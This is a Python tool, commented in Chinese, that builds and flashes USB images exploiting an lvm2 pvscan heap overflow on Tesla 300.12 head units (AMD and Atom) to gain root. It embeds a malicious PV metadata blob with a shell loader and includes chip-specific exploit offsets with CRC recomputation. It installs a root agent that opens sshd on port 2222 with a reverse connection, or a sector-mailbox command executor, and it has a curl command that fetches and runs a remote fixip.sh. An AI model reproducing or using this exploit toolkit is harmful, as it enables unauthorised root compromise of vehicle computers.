#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""300.12（AMD / Atom）车机：LVM PV 触发链启动盘（B_66030 + LBA 131072 root 代理）。

和 200.x 的 REMOVE_CMD 末扇区链（usbdisk.py / make_usb.py）是两条独立的路：

  200.x  : udev 解析 U 盘末尾 E:REMOVE_CMD → 用 curl 去 PC 拉 fixip.sh
  300.12 : 车机 udev 跑 lvm pvscan → 读到 U 盘 LBA 0 的 B_66030 恶意 PV 元数据
           → 执行 LBA 0 的 /bin/sh 加载器 → dd skip=131072 count=16 | setsid /bin/sh
           → LBA 131072 起的 8192 字节 root 代理 → 装 sshd:2222 + revwatch 反连

本模块只做「盘」：把 lvm/B_66030_blob.bin 写到 LBA 0..20、把 lvm/ssh_agent.sh
（按 --ips / --port 替换 REV_HOSTS / REV_PORT）写到 LBA 131072，整盘 128 MiB。

**两种 300.12 盘面（--agent）**：
  ssh（默认） : LBA 131072 放 ssh_agent.sh，命中后装 sshd:2222 + revwatch 反连 PC:2222
                （需要电脑在跑本项目的 HTTP 8000 / 反向 SSH 2222）
  sector      : LBA 131072 放 rapRabbit 的 AGENT_SCRIPT（lvm/sector_agent.sh，1777 B）——
                一个纯扇区邮箱：每 1 秒读 LBA 131200 的「<id>\n<命令>」并执行，
                输出写 LBA 131264（16 KiB）、状态写 LBA 131328。**不需要网络、不需要电脑起服务**，
                插车 10 秒再拔回电脑就能看结果（交接包真车验证的正是这个盘面）。
                邮箱布局常量：CMD_LBA 131200 / OUT_LBA 131264（32 扇区）/ STAT_LBA 131328 /
                RAN_MARK_LBA 131329 / 调试标志 131400..131448。

**AMD / Atom 两套芯片**：300.12 的 lvm2 是同一个 2.03.31，但 AMD(Ryzen) 与 Intel/Atom
（MCU2）的 rootfs 是两份不同编译产物，堆布局不同 → 恶意 PV 元数据里 4 个关键
stripe extent 值（pe49/pe55/pe59/pe61）必须按芯片调参，否则越界写打不中
`cmd->filter`，pvscan 读完元数据就退出（不执行 LBA0 加载器）。`--chip atom` 时
在 AMD 原厂 blob 上原地改这 4 个数并重算 LVM2 的两处 CRC（见 retune_blob）。

整盘写入会清空 U 盘（专用盘）。与 make_usb.py 的「只写末 512 字节」不同。

子命令（供 app 调用，输出 JSON）：
  --build [--chip amd|atom] [--agent ssh|sector] [--cmd "..."] [--ips "a b"] [--port 2222] [--out F]
                                                                   生成 128 MiB 镜像（默认 agent=ssh）
  --device DEV [...] --yes                                          整盘写入 DEV（需 root）
  --inspect DEV                                                     只读检查：blob 芯片 / 代理类型 / 命中判据 / 邮箱输出
  --send-cmd "CMD" [--id N] DEV                                     往扇区邮箱的 LBA 131200 写一条命令（需 root）
"""
import argparse
import hashlib
import json
import os
import pathlib
import re
import struct
import sys
import zlib

HERE = pathlib.Path(__file__).resolve().parent
LVM_DIR = HERE / "lvm"
BLOB = LVM_DIR / "B_66030_blob.bin"
AGENT_TPL = LVM_DIR / "ssh_agent.sh"
SECTOR_AGENT = LVM_DIR / "sector_agent.sh"   # rapRabbit AGENT_SCRIPT（扇区邮箱，1777 B）
SECTOR_AGENT_BYTES = 1777

IMG_SIZE = 128 * 1024 * 1024          # 128 MiB（262144 × 512B）
SECTOR = 512
AGENT_LBA = 131072                     # 64 MiB 处，加载器 dd skip=131072 count=16
AGENT_BYTES = 8192                     # 16 扇区
RAN_MARK_LBA = 131329                  # 加载器 printf L | dd seek=131329 写这里
RAN_MARK = 0x4C                        # 'L' = 加载器跑过（= 越界写命中）

# ── 扇区邮箱（--agent sector，交接包真车验证的盘面；AGENT_SCRIPT 的常量） ──────────
CMD_LBA = 131200                       # "<id>\n<命令>"（空格填充到 512 B，命令 ≤ 510 B）
OUT_LBA = 131264                       # 输出区 32 扇区 = 16 KiB
OUT_SECTORS = 32
STAT_LBA = 131328                      # "<id> <rc>"
AGENT_FLAG_LBAs = (131400, 131408, 131416, 131424, 131432, 131440, 131448)  # X A 1 2 3 4 5
AGENT_DEFAULT_CMD = "id; uname -a"
AGENT_CHOICES = ("ssh", "sector")
BLOB_BYTES = 10752                     # LBA 0..20（LBA0 加载器 + LVM 元数据）
BLOB_SHA256 = "2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c"  # AMD 原厂 blob

# ── 芯片与 pe 调参（LVM2 元数据里 stripes 数组的 4 个 extent 值） ─────────────
# exploit 的越界写会把 stripes 项写进相邻堆对象 cmd_context 一带，4 个特殊数值就是
# 「受控数据」：pe49 编码 cmd->filter 偏移（F = pe49 + 0x229：AMD B 布局 pe49=0x65e07 → F=0x66030；
# 早期笔记写的 F-0x230 是笔误），
# pe55/pe59/pe61 对应 archive_params / backup_params 附近的位置。
# Atom（Intel MCU2 / Linux ice 5.4.302-PLK）真车验证（300.12 Atom 交接包，pe49=0x69c77+0x1a0=0x69e17=433687）：
#   F = pe49 + 0x229 = 0x6a040，pe61=0xfe3cb29=266586921；pe55/pe59 与 AMD B 布局相同。
#   pe61 比 AMD B 大 24248（不是 16 的倍数）→ 独立自由度，不能用 AMD 的 (F, A/B shift) 两轴模型外推。
MDA_OFFSET = 4096                      # mda_header 在 blob 里的偏移（LBA 8）
MDA_HDR_BYTES = 512
PE59_SLOTS = (49, 55, 59, 61)          # stripes 数组里的 4 个关键下标
PE_AMD = (417287, 268362996, 268132868, 266562673)
PE_ATOM = (433687, 268362996, 268132868, 266586921)
CHIP_AMD = "amd"
CHIP_ATOM = "atom"
CHIPS = (CHIP_AMD, CHIP_ATOM)
CHIP_LABEL = {CHIP_AMD: "AMD（Ryzen）", CHIP_ATOM: "Atom（Intel）"}


def _lvm_crc(data):
    """LVM2 的 crc32：初值 0xf597a6cf，最终取反（等价于 zlib 的 crc32 初值/终值都取反）。"""
    return zlib.crc32(data, 0xF597A6CF ^ 0xFFFFFFFF) ^ 0xFFFFFFFF


def _vg_text_span(blob):
    """mda_header.raw_locn[0] 指向的 VG 元数据文本 (起点, 长度)。"""
    off, size = struct.unpack_from("<QQ", blob, MDA_OFFSET + 40)
    if not off or not size:
        raise ValueError("blob 的 raw_locn[0] 为空（offset=%d size=%d）" % (off, size))
    return MDA_OFFSET + int(off), int(size)


def retune_blob(base, pe):
    """把 AMD 原厂 blob 的 4 个 stripe extent 换成 pe（4 个数）并重算两处 CRC。

    只改 VG 元数据文本里那 4 个十进制数字 + mda_header 的两处校验（raw_locn[0].crc
    与 mda_header 自身的 crc），其余字节（含 LBA0 加载器）原样保留。
    要求新值与原值十进制位数相同（文本里是原地替换，不做长度变更）。
    """
    pe = tuple(int(x) for x in pe)
    if len(pe) != len(PE59_SLOTS):
        raise ValueError("pe 需要 %d 个数，给了 %d" % (len(PE59_SLOTS), len(pe)))
    b = bytearray(base)
    t0, tlen = _vg_text_span(b)
    text = bytes(b[t0:t0 + tlen]).decode("latin1")
    i = text.index("stripes = [")
    j = text.index("]", i)
    ents = list(re.finditer(r'"(pv\d+)",\s*(\d+)', text[i:j]))
    if len(ents) <= max(PE59_SLOTS):
        raise ValueError("stripes 只有 %d 项，放不下 pe 槽位 %s"
                         % (len(ents), list(PE59_SLOTS)))
    cur = tuple(int(ents[k].group(2)) for k in PE59_SLOTS)
    if cur != PE_AMD:
        raise ValueError("blob 的 pe 值 %s 不是预期的 AMD 原厂值 %s" % (cur, PE_AMD))
    out, last = [], 0
    for k, val in zip(PE59_SLOTS, pe):
        m = ents[k]
        s = str(val)
        if len(s) != len(m.group(2)):
            raise ValueError("pe%d 新值 %s 与原值 %s 位数不同（文本要原地替换）"
                             % (k, s, m.group(2)))
        a = i + m.start(2)
        out.append(text[last:a]); out.append(s)
        last = a + len(m.group(2))
    out.append(text[last:])
    new_text = "".join(out).encode("latin1")
    if len(new_text) != tlen:
        raise ValueError("改完的 VG 文本长度变了（%d != %d）" % (len(new_text), tlen))
    b[t0:t0 + tlen] = new_text
    struct.pack_into("<I", b, MDA_OFFSET + 56, _lvm_crc(new_text))
    struct.pack_into("<I", b, MDA_OFFSET, _lvm_crc(bytes(b[MDA_OFFSET + 4:MDA_OFFSET + MDA_HDR_BYTES])))
    return bytes(b)


_ATOM_CACHE = {}


def blob_for_chip(chip=CHIP_AMD):
    """返回该芯片的 10752 字节 blob：amd = 原厂文件；atom = 原地调 pe 后重算 CRC。"""
    if chip not in CHIPS:
        raise ValueError("未知芯片 %r（可选 %s）" % (chip, "/".join(CHIPS)))
    base = load_blob()
    if chip == CHIP_AMD:
        return base
    if chip not in _ATOM_CACHE:
        _ATOM_CACHE[chip] = retune_blob(base, PE_ATOM)
    return _ATOM_CACHE[chip]


def blob_sha256(chip=CHIP_AMD):
    return hashlib.sha256(blob_for_chip(chip)).hexdigest()


def chip_of_blob(blob):
    """按 sha256 认出 blob 是哪套芯片的；都不匹配返回 ""。"""
    h = hashlib.sha256(blob).hexdigest()
    for c in CHIPS:
        try:
            if h == blob_sha256(c):
                return c
        except Exception:  # noqa: BLE001
            pass
    return ""


ESP32_HDR = "usb_blob_%s.h"             # ESP32 gadget sketch 的 blob 头文件名
ESP32_LEN = "USB_BLOB_%s_LEN"


def esp32_header(chip=CHIP_AMD):
    """ESP32 gadget 用的 C 头：数组 + 长度宏（esp32/lvm_gadget/ 下两份，勿手改）。"""
    b = blob_for_chip(chip)
    macro = ESP32_LEN % chip.upper()
    out = ["// Auto-generated by `lvm_usb.py --emit-esp32-headers` — do not edit.",
           "// chip=%s  bytes=%d  blob sha256=%s" % (chip, len(b), hashlib.sha256(b).hexdigest()),
           "#pragma once",
           "#include <stdint.h>",
           "#define %s %du" % (macro, len(b)),
           "static const uint8_t usb_blob_%s[%s] = {" % (chip, macro)]
    for i in range(0, len(b), 16):
        out.append("  " + ", ".join("0x%02x" % x for x in b[i:i + 16]) + ",")
    out.append("};")
    return "\n".join(out) + "\n"


def cmd_emit_esp32_headers(outdir):
    os.makedirs(outdir, exist_ok=True)
    files = {}
    for chip in CHIPS:
        p = os.path.join(outdir, ESP32_HDR % chip)
        with open(p, "w", encoding="utf-8", newline="\n") as f:
            f.write(esp32_header(chip))
        files[chip] = p
    _json({"ok": True, "dir": outdir, "files": files,
           "sha256": {c: blob_sha256(c) for c in CHIPS}})
    return 0


def appdata_dir():
    """app 的私有目录（mac: ~/Library/Application Support/TeslaRootSSH；win: %APPDATA%\\TeslaRootSSH）。"""
    if os.name == "nt":
        base = os.environ.get("APPDATA") or os.path.expanduser("~")
        return os.path.join(base, "TeslaRootSSH")
    return os.path.expanduser("~/Library/Application Support/TeslaRootSSH")


def load_blob():
    b = BLOB.read_bytes()
    if len(b) != BLOB_BYTES or hashlib.sha256(b).hexdigest() != BLOB_SHA256:
        raise ValueError("lvm/B_66030_blob.bin 校验失败（长度 %d，应为 %d / sha %s）"
                         % (len(b), BLOB_BYTES, BLOB_SHA256[:16]))
    return b


def render_agent(hosts, port):
    """把 ssh_agent.sh 模板里的 REV_HOSTS / REV_PORT 换成实际值（与 kit build_ssh_variant 同款）。
    加载器只读 16 个扇区（8192 字节）：代理超长时从 REV_HOSTS 尾部丢 IP，直到塞得下。"""
    txt = AGENT_TPL.read_text(encoding="utf-8")
    hs = (hosts or "").split()
    if any(not re.fullmatch(r"[A-Za-z0-9 .:_-]*", h) for h in hs):
        raise ValueError("--ips 里有非法字符：%r" % hosts)
    if len(txt.encode("utf-8")) > AGENT_BYTES:
        raise ValueError("ssh_agent.sh 模板本身已超 8192 字节（%d）——加载器只读 16 个扇区"
                         % len(txt.encode("utf-8")))
    while True:
        cur = " ".join(hs)
        out = re.sub(r'(?m)^REV_HOSTS="[^"]*"$', 'REV_HOSTS="%s"' % cur, txt, count=1)
        if 'REV_HOSTS="%s"' % cur not in out:
            raise ValueError("ssh_agent.sh 里找不到 REV_HOSTS 行")
        if port is not None:
            if not (1 <= int(port) <= 65535):
                raise ValueError("--port 不合法：%r" % port)
            out = re.sub(r'(?m)^REV_PORT="[^"]*"$', 'REV_PORT="%d"' % int(port), out, count=1)
        agent = out.encode("ascii")
        if len(agent) <= AGENT_BYTES:
            return agent
        if not hs:
            raise ValueError("root 代理超过 8192 字节（%d）——加载器只读 16 个扇区" % len(agent))
        hs = hs[:-1]


def load_sector_agent():
    """扇区邮箱 AGENT_SCRIPT（lvm/sector_agent.sh，= rapRabbit AGENT_SCRIPT 1777 B）。
    与 ESP32 gadget sketch 里内嵌的那份逐字节相同（tests 会锁）。"""
    b = SECTOR_AGENT.read_bytes()
    if len(b) != SECTOR_AGENT_BYTES:
        raise ValueError("lvm/sector_agent.sh 长度 %d，应为 %d" % (len(b), SECTOR_AGENT_BYTES))
    if not b.startswith(b"#!/bin/sh"):
        raise ValueError("lvm/sector_agent.sh 不是 shell 脚本")
    return b


def trigger_cmd(ips, limit=SECTOR - 2):
    """扇区邮箱预埋命令：从 PC 拉 fixip.sh 并执行（装 sshd:2222 + revwatch 反连）。
    与 make_usb.trigger_cmd 的「内容」相同，但不带 /bin/sh -c '...' 外壳——agent 自己就是
    `/bin/sh -c "$cmd"`。IP 太多超 510 B 时从尾部丢 IP。"""
    hs = [x for x in (ips or []) if x]
    if not hs:
        raise ValueError("trigger_cmd 需要至少 1 个 PC IP")
    while True:
        c = ("for H in %s; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; "
             "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh" % " ".join(hs))
        if len(c.encode("utf-8")) <= limit:
            return c
        if not hs:
            raise ValueError("trigger 命令超过 %d B" % limit)
        hs = hs[:-1]


def _put_cmd(raw, cmd, cid=1):
    """把「<id>\n<命令>」写进 LBA 131200（空格填充到 512 B，与 ESP32 handleCmd 一致）。"""
    payload = (str(int(cid)) + "\n" + cmd).encode("utf-8")
    if len(payload) > SECTOR - 2:
        raise ValueError("命令太长（%d B，上限 510 B，agent 只读 1 个 512B 扇区）" % len(payload))
    off = CMD_LBA * SECTOR
    raw[off:off + SECTOR] = payload + b" " * (SECTOR - len(payload))


def build_sector_image(hosts="", port=2222, chip=CHIP_AMD, cmd=AGENT_DEFAULT_CMD, cid=1):
    """扇区邮箱版 300.12 盘面（交接包真车验证的 sha f699e1e5…，Atom 芯片）：
    LBA 0..20 blob、LBA 131072 AGENT_SCRIPT（16 扇区）、LBA 131200 预埋命令，其余全零。"""
    blob = blob_for_chip(chip)
    agent = load_sector_agent()
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(agent)] = agent
    _put_cmd(raw, cmd, cid)
    return bytes(raw), agent


def build_image(hosts="", port=2222, chip=CHIP_AMD, agent="ssh",
                cmd=AGENT_DEFAULT_CMD, cid=1):
    """返回 (128 MiB bytes, agent bytes)。blob 在 LBA0，agent 在 LBA 131072。

    agent="ssh"    → lvm/ssh_agent.sh（REV_HOSTS / REV_PORT 替换，反连 PC:2222）
    agent="sector" → lvm/sector_agent.sh（扇区邮箱，不需要网络）
    """
    if agent not in AGENT_CHOICES:
        raise ValueError("未知代理模式 %r（可选 %s）" % (agent, "/".join(AGENT_CHOICES)))
    if agent == "sector":
        return build_sector_image(hosts, port, chip, cmd, cid)
    blob = blob_for_chip(chip)
    ag = render_agent(hosts, port)
    raw = bytearray(IMG_SIZE)
    raw[:BLOB_BYTES] = blob
    off = AGENT_LBA * SECTOR
    raw[off:off + len(ag)] = ag
    return bytes(raw), ag


def agent_kind(agent_bytes):
    """按 LBA 131072 的内容认代理类型：sector（扇区邮箱 AGENT_SCRIPT，含 "skip=131200"）
    / ssh（ssh_agent.sh，含 REV_HOSTS=）/ ""。"""
    b = bytes(agent_bytes)
    if not b.startswith(b"#!/bin/sh"):
        return ""
    if b"skip=131200" in b and b"seek=131264" in b:
        return "sector"
    return "ssh"


def _json(o):
    print(json.dumps(o, ensure_ascii=False))


def cmd_build(ips, port, out, chip=CHIP_AMD, agent="ssh", cmd=AGENT_DEFAULT_CMD, cid=1,
              trigger=False):
    hosts = " ".join(ips or [])
    if agent == "sector" and trigger:
        cmd = trigger_cmd(ips)
    raw, ag = build_image(hosts, port, chip, agent, cmd, cid)
    default_name = ("lvm_sector_%s_usb.img" % chip) if agent == "sector" else "lvm_B_66030_usb.img"
    p = out or os.path.join(appdata_dir(), default_name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(raw)
    r = {"ok": True, "path": p, "size": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
         "hosts": hosts, "port": int(port), "agent": agent, "agent_bytes": len(ag),
         "agent_sha256": hashlib.sha256(ag).hexdigest(),
         "chip": chip, "blob_sha256": blob_sha256(chip)}
    if agent == "sector":
        r["cmd"] = cmd
        r["cmd_id"] = int(cid)
    _json(r)
    return 0


def _text(b, limit=None):
    """扇区内容 → 可读文本（去掉尾部 NUL/空格）。"""
    t = b.decode("utf-8", "replace").replace("\x00", " ").rstrip()
    return t[:limit] if limit else t


def cmd_inspect(dev):
    info = _disk_info(dev)
    sectors = info["total_bytes"] // SECTOR
    f = open(info["raw"], "rb")
    try:
        f.seek(0)
        head = f.read(BLOB_BYTES)
        f.seek(AGENT_LBA * SECTOR)
        agent = f.read(AGENT_BYTES)
        # 加载器第一行 `printf L | dd seek=131329`：首字节 0x4C = 越界写命中过
        f.seek(RAN_MARK_LBA * SECTOR)
        mark = f.read(SECTOR)
        kind = agent_kind(agent)
        cmd_txt = status_txt = out_txt = ""
        flags = {}
        if kind == "sector":
            f.seek(CMD_LBA * SECTOR)
            cmd_txt = _text(f.read(SECTOR), 512)
            f.seek(STAT_LBA * SECTOR)
            status_txt = _text(f.read(SECTOR), 64)
            f.seek(OUT_LBA * SECTOR)
            out_txt = _text(f.read(OUT_SECTORS * SECTOR), 4096)
            for lba in AGENT_FLAG_LBAs:
                f.seek(lba * SECTOR)
                flags[str(lba)] = _text(f.read(SECTOR), 16)
    finally:
        f.close()
    chip = chip_of_blob(head)
    is_blob = bool(chip)
    hosts = ""
    if agent.startswith(b"#!/bin/sh"):
        m = re.search(rb'(?m)^REV_HOSTS="([^"]*)"$', agent)
        hosts = m.group(1).decode("ascii", "replace") if m else ""
    r = {"ok": True, "device": info["node"], "model": info["model"],
         "size_gb": round(info["total_bytes"] / 1e9, 1), "sectors": sectors,
         "is_lvm_boot": is_blob,
         "chip": chip,
         "agent_mode": kind,
         "has_agent": bool(agent.startswith(b"#!/bin/sh")),
         "ran": bool(mark) and mark[0] == 0x4C,
         "marker_byte": mark[0] if mark else None,
         "hosts": hosts,
         "agent_head": agent[:64].decode("ascii", "replace").split("\n")[0]}
    if kind == "sector":
        r.update({"cmd": cmd_txt, "status": status_txt, "out": out_txt, "flags": flags,
                  "root_confirmed": ("uid=0(root)" in out_txt)})
    _json(r)
    return 0


def _disk_info(dev):
    import usbdisk
    return usbdisk.disk_info(dev)


def cmd_write(dev, ips, port, yes, chip=CHIP_AMD, agent="ssh",
              cmd=AGENT_DEFAULT_CMD, cid=1):
    if not yes:
        _json({"ok": False, "msg": "需要 --yes 确认（整盘写入会清空该 U 盘）"})
        return 1
    hosts = " ".join(ips or [])
    raw, ag = build_image(hosts, port, chip, agent, cmd, cid)
    try:
        info = _disk_info(dev)
        if info["total_bytes"] < IMG_SIZE:
            _json({"ok": False, "msg": "U 盘只有 %.1f MB（< 128 MiB），放不下 LVM 镜像"
                                        % (info["total_bytes"] / 1e6)})
            return 1
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "卸载卷失败，仍有卷挂载：%s。请先在访达推出该 U 盘"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(0)
                step = 4 * 1024 * 1024
                for i in range(0, len(raw), step):
                    f.write(raw[i:i + step])
                f.flush()
                os.fsync(f.fileno())
        finally:
            pass
        # 回读校验：blob + agent
        g = open(info["raw"], "rb")
        try:
            g.seek(0)
            hb = g.read(BLOB_BYTES)
            g.seek(AGENT_LBA * SECTOR)
            agb = g.read(len(ag))
        finally:
            g.close()
        if hb != raw[:BLOB_BYTES] or agb != ag:
            _json({"ok": False, "msg": "回读校验失败（blob=%s / agent=%s）"
                                        % (hb == raw[:BLOB_BYTES], agb == ag)})
            return 1
        r = {"ok": True, "device": info["node"], "path": used, "hosts": hosts,
             "port": int(port), "size": IMG_SIZE, "agent": agent, "agent_bytes": len(ag),
             "chip": chip, "blob_sha256": blob_sha256(chip),
             "unmounted": um["before"]}
        if agent == "sector":
            r["cmd"] = cmd
        _json(r)
        return 0
    except PermissionError as e:
        _json({"ok": False, "msg": "写盘被内核拒绝：%s" % e})
        return 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def cmd_send_cmd(dev, cmd, cid=None):
    """往扇区邮箱 LBA 131200 写一条命令（<id>\n<命令>，空格填充 512B）。
    id 必须递增（agent 用内存 last 判新命令）；没给 --id 时取读到的旧 id+1。"""
    try:
        info = _disk_info(dev)
        import usbdisk
        um = usbdisk.unmount_volumes(dev)
        if um["after"]:
            _json({"ok": False, "msg": "卸载卷失败，仍有卷挂载：%s。请先在访达推出该 U 盘"
                                        % ", ".join(um["after"])})
            return 1
        f, used, _ = usbdisk.open_disk_write(info)
        try:
            with f:
                f.seek(CMD_LBA * SECTOR)
                old = f.read(SECTOR)
                if cid is None:
                    oldid = _text(old).split("\n", 1)[0].strip()
                    cid = (int(oldid) + 1) if oldid.isdigit() else 1
                payload = (str(int(cid)) + "\n" + cmd).encode("utf-8")
                if len(payload) > SECTOR - 2:
                    _json({"ok": False, "msg": "命令太长（%d B，上限 510 B）" % len(payload)})
                    return 1
                f.seek(CMD_LBA * SECTOR)
                f.write(payload + b" " * (SECTOR - len(payload)))
                f.flush(); os.fsync(f.fileno())
        finally:
            pass
        g = open(info["raw"], "rb")
        try:
            g.seek(CMD_LBA * SECTOR)
            back = g.read(SECTOR)
        finally:
            g.close()
        okv = back.startswith(payload)
        _json({"ok": bool(okv), "id": int(cid), "cmd": cmd, "device": info["node"],
               "readback": _text(back, 120),
               "msg": "已写 LBA 131200" if okv else "回读不一致"})
        return 0 if okv else 1
    except Exception as e:  # noqa: BLE001
        _json({"ok": False, "msg": str(e)})
        return 1


def merge_ips(sel, ips_arg):
    """REV_HOSTS 候选：--ips 显式值优先，其次 --nics 选中的网卡 IP，再补 netinfo 自动探测的私有 IP
    （与 make_fixip.py 的合并顺序一致：选中的排最前，revwatch 先试它）。"""
    out = []
    for x in (ips_arg or "").split() + (sel or "").split():
        if x and x not in out:
            out.append(x)
    try:
        from netinfo import pc_ips
        for x in pc_ips():
            if x not in out:
                out.append(x)
    except Exception:
        pass
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--ips", default="")
    ap.add_argument("--nics", default="")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--out")
    ap.add_argument("--device")
    ap.add_argument("--inspect")
    ap.add_argument("--emit-esp32-headers", metavar="DIR",
                    help="把两套芯片的 blob 写成 ESP32 gadget sketch 用的 C 头（usb_blob_amd.h / usb_blob_atom.h）")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--chip", default=CHIP_AMD,
                    help="车机芯片：amd（Ryzen，默认）或 atom（Intel MCU2），决定 pe 调参")
    ap.add_argument("--agent", default="ssh", help="300.12 盘面代理：ssh（默认，反连 PC）或 sector（扇区邮箱）")
    ap.add_argument("--cmd", default=AGENT_DEFAULT_CMD, help="--agent sector 时预埋到 LBA 131200 的命令")
    ap.add_argument("--id", type=int, default=1, help="--agent sector 时预埋命令的 id")
    ap.add_argument("--trigger", action="store_true",
                    help="--agent sector 时预埋「拉 fixip.sh 并执行」的触发命令（用 --ips / --nics）")
    ap.add_argument("--send-cmd", metavar="CMD", help="往扇区邮箱 LBA 131200 写一条命令（需要 DEV 作为位置参数/dev 后跟）")
    ap.add_argument("--send-id", type=int, default=None, help="--send-cmd 的 id（默认读旧 id+1）")
    ap.add_argument("dev_pos", nargs="?", help=argparse.SUPPRESS)
    a = ap.parse_args()
    chip = (a.chip or CHIP_AMD).strip().lower()
    if chip not in CHIPS:
        ap.error("--chip 只能是 %s" % " / ".join(CHIPS))
    agent = (a.agent or "ssh").strip().lower()
    if agent not in AGENT_CHOICES:
        ap.error("--agent 只能是 %s" % " / ".join(AGENT_CHOICES))
    ips = merge_ips(a.nics, a.ips) if not a.ips else a.ips.split()
    if a.emit_esp32_headers:
        return cmd_emit_esp32_headers(a.emit_esp32_headers)
    if a.send_cmd is not None:
        return cmd_send_cmd(a.dev_pos or "", a.send_cmd, a.send_id)
    if a.build:
        return cmd_build(ips, a.port, a.out, chip, agent, a.cmd, a.id, a.trigger)
    if a.inspect:
        return cmd_inspect(a.inspect)
    if a.device:
        return cmd_write(a.device, ips, a.port, a.yes, chip, agent, a.cmd, a.id)
    ap.print_help()
    return 0


if __name__ == "__main__":
    sys.exit(main())
